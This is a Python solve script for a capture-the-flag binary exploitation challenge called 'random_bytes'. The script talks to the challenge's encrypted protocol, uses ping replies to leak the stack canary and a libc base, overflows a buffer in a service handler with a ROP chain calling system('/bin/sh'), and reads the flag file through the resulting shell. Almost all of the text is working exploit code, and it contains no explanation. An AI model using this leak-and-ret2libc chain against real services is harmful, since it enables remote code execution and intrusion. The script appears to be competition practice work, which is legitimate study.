import sys, struct, time, select
sys.path.insert(0, "C:/dev/repos/ctf/pwn/random_bytes/handout")
from tgdc_client import Session, SockIO, C, i32, i64, Closed

HOST, PORT = sys.argv[1], int(sys.argv[2])
p64 = lambda v: struct.pack("<Q", v & 0xffffffffffffffff)

LIBC_LEAK_OFF = 0x40; LIBC_LEAK_DELTA = 0x19b4e0; CANARY_OFF = 0x18
SYSTEM=0x4c490; BINSH=0x197031; POP_RDI=0x277e5; RET=0x277e6

class WSock(SockIO):
    def recv(self):
        r,_,_ = select.select([self.s],[],[],1.0)
        if not r: return b""
        d = self.s.recv(65536)
        if not d: raise Closed("closed")
        return d

s = Session(WSock(HOST, PORT), "C:/dev/repos/ctf/pwn/random_bytes/handout/dc_public.pem").handshake()

# --- leak canary + libc via ping padding ---
best=b""
for k in range(10):
    s.send_encrypted(i32(C["ping"]) + i64(k)); a=s.recv_encrypted()
    if len(a["padding"])>len(best): best=a["padding"]
canary = struct.unpack_from("<Q", best, CANARY_OFF)[0]
libc   = struct.unpack_from("<Q", best, LIBC_LEAK_OFF)[0] - LIBC_LEAK_DELTA
print("[*] canary = %#018x" % canary)
print("[*] libc   = %#018x" % libc)
assert canary & 0xff == 0 and libc & 0xfff == 0, "leak sanity failed"

# --- stack overflow in handle_service -> ROP ret2system("/bin/sh") ---
body  = b"A"*0x1008
body += p64(canary)
body += b"B"*0x28            # saved rbx/rbp/r12/r13 region up to return addr
body += p64(libc+POP_RDI) + p64(libc+BINSH) + p64(libc+RET) + p64(libc+SYSTEM)
s.send_encrypted(body)
time.sleep(0.5)

# --- drive the shell over the raw socket ---
sock = s.io.s
try: sock.recv(65536)   # drain CONSTRUCTOR_ID_INVALID reply
except Exception: pass
sock.sendall(b"cat /opt/tg/flag.txt; echo END\n")
time.sleep(1.0)
buf=b""
for _ in range(10):
    r,_,_=select.select([sock],[],[],1.0)
    if not r: break
    d=sock.recv(65536)
    if not d: break
    buf+=d
    if b"END" in buf: break
import re
m=re.search(rb"LISATHON\{[^}]*\}", buf)
print("[+] FLAG:", m.group().decode() if m else "(not found)")
sys.stdout.write(buf.decode("latin1"))
